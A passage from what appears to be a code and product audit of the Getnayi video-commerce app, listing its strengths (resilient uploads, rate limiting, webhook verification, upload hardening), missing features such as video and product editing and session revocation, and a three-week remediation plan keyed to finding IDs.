| **Cold-start / boot failure** | `AppBoot.tsx` — 6s soft / 9s hard timeout, one retry, focus management, "couldn't reach Getnayi" overlay. Best state machine in the repo. |
| **Upload** | Tus-resumable with `findPreviousUploads`/`resumeFromPreviousUpload`, retry ladder `[0,3,5,10,20,60]s`, phases idle→uploading→processing→submitting→done, `setAppBusy` blocks silent reload mid-upload, keyboard-accessible dropzone, `aria-live` progress. |
| **Feed** | Five distinct states (see M-16), network-quality-aware preload, autoplay-block → mute retry → tap-to-play fallback, `video_error` telemetry. |
| **Playback** | `PlaybackManager` owns hls.js (dynamically imported) with a retry policy; `buffering` wired to `waiting`/`stalled`. |
| **Comments** | Single shared layer, server-as-source-of-truth, no optimistic inserts, toast on failure. |
| **Rate-limit coverage** | A central registry (`src/lib/rate-limit-registry.ts`) classifies all 112 main-app routes, middleware enforces it on `/api/:path*`, and `npm run verify:rate-limits` fails the build on an unclassified route. Upstash-backed with a documented memory fallback. (Keying is the weak part — see M-1.) |
| **Pagination caps** | Every route that reads `limit`/`page` clamps it — zero unbounded user-supplied limits found. |
| **Webhooks** | Both `webhooks/razorpay` and `webhooks/bunny` verify signatures; Razorpay HMACs the raw body with `timingSafeEqual` **before** parsing and derives an idempotency key from the event id. |
| **Cron auth** | All three cron routes compare `CRON_SECRET` in constant time and 401 before doing any work. |
| **Destructive endpoints** | `me/delete` is a permanent 410 tombstone with a 20/hr user limit; `me/export` requires a reauth ticket, is limited to 3/hr, and ships `no-store` + attachment disposition. |
| **Upload hardening** | `me/avatar` and `products/upload-image`: 5 MB cap, magic-byte sniffing, 60 MP input ceiling, `sharp` re-encode, old-file cleanup scoped to the user's own prefix. `videos/create-upload`: 2 GB cap, MIME allowlist, user+IP limits, idempotency-key reuse. |
| **Comment pipeline** | Rate limit + Turnstile + 600-char cap + cooldown + spam scoring + shadow-ban + idempotency key + viewer-scoped cache key. |
| **Destructive confirms (main app)** | `window.alert` = 0, `window.confirm` = 0 — custom `Sheet` confirmations throughout (e.g. `MediaSettingsClient.tsx:216-233`). |
| **Content resilience** | `useContent` (36 files): in-flight dedupe, 60s TTL, 5s timeout, fallback copy. No blank UI on copy failure. |

---

# Missing features / product gaps

| Gap | Status | Note |
|---|---|---|
| Notification centre at `/alerts` | **Broken** | See BL-1 — the centre is actually `/activity` |
| Auth submit failure handling | **Absent** | See BL-4 — four forms can spin forever with no error |
| Grievance officer identity (statutory) | **Placeholder** | See BL-5 — name/address are bracketed counsel notes, page unlinked |
| Error-vs-missing distinction on public pages | **Absent** | See H-13 — an outage renders "account not found" / a hard 404 |
| Scheduled posting | Intentionally absent | `scheduledAt` + `publish_video(p_scheduled_at)` still ship; no publisher. UI removed. Don't re-add UI without the worker. |
| Email bounce handling | Absent | ZeptoMail dispositions are async and unwired; `sendEmail` logs non-`EM_104` codes only |
| In-app checkout / cart | Intentionally absent | Phase 1 = external links only |
| Landing page / waitlist / A-B | Data-only | Landing and A/B console deleted; `/api/waitlist`, `/api/weekly` have no caller |
| Moderation bulk / claim / undo | Absent | See H-9 |
| Admin column sorting | Absent | See M-11 |
| Client-side error telemetry | Absent | See L-1 |
| Per-route error recovery | Absent | See H-1, H-6 |
| Slow-network degrades outside feed | Absent | See M-15 |
| Success confirmations (main app) | Nearly absent | `SuccessState` unused; only `PublishSuccess` and toasts |
| **Video edit (title/description/visibility/category)** | **Absent** | `api/videos/[id]/route.ts` exports `GET, DELETE` only — a published video can never be edited through any API |
| **Comment edit** | **Absent** | `api/videos/[id]/comments/[commentId]/route.ts` exports `DELETE` only |
| **Product create / update / delete** | **Absent** | `api/products/route.ts` and `api/products/[id]/route.ts` are `GET` only; products are created inline by `POST /api/videos` and cannot be changed |
| **Deal edit / delete** | **Absent** | `api/deals/[id]/route.ts` is `GET` only |
| **Application withdraw / resubmit** | **Absent** | `brand/application`, `creator/application` are `GET, POST` — a declined creator cannot withdraw or retry |
| **Follow-state read** | **Absent** | `api/users/[id]/follow/route.ts` is `POST` (toggle) only; the profile payload is the only way to learn the state |
| **Comment like** | **Absent** | Like endpoints exist for videos only |
| **Single-notification delete** | **Absent** | `api/notifications/route.ts` is `GET, PATCH` (mark-read); there is no `notifications/[id]` |
| **Session management / server logout** | **Absent** | No `/api/me/sessions` (list/revoke); sign-out is client-side only, and `auth/change-password` does not revoke sibling sessions |
| **Deal self-posting by brands** | **Disabled** | `api/deals/new/route.ts:23-26` returns 403 to non-admins, so the documented `brand_profile_complete()` gate and plan ceiling are unreachable dead code |

---

# Recommended order

**Week 1 — stop the bleeding**
1. BL-4 `try/catch/finally` on the 4 auth submits (≈10 minutes, highest value in the audit)
2. BL-1 `/alerts` (one file or a four-line deletion)
3. BL-2 admin API `401 JSON` + one `adminMutate` helper
4. BL-3 broadcast confirmation
5. BL-5 grievance officer name + address (and link the page)
6. H-2 `notFound()` on the 8 dynamic routes
7. `global-error.tsx` (H-1)

**Week 2 — the cheap, visible wins**
8. H-3 add `loading.tsx` to the 28 uncovered routes (mechanical, `LoadingState` already exists)
9. H-14 three `Suspense` fallbacks (three one-liners)
10. H-4 adopt `ErrorState`/`EmptyState` or delete them
11. H-13 error-vs-missing on the 5 public entity pages
12. H-7 shared `useAdminList` with `loadError` + Retry (copy `deals:340-347`)
13. H-6 admin route states (start with `(panel)/error.tsx` + `loading.tsx`)
14. H-8 the three missing confirms
15. H-11 `try/catch` on the 4 analytics routes (copy `users/[id]:38-41`)

**Week 3 — consistency**
16. H-10 width rule violations
17. H-5 `AbortController` on the 40 files
18. H-9 moderation bulk/claim/undo
19. H-12 admin skip link
20. M-1 key rate limits on the account, and fix `quiet-hours` (one-line key change)
21. M-7 admin pagination bug
22. M-21 the five throwing pages → retry cards

**Backlog**
M-2…M-23, L-1…L-12, plus the missing mutation endpoints (video edit, product CRUD, session management) which are product decisions, not fixes.
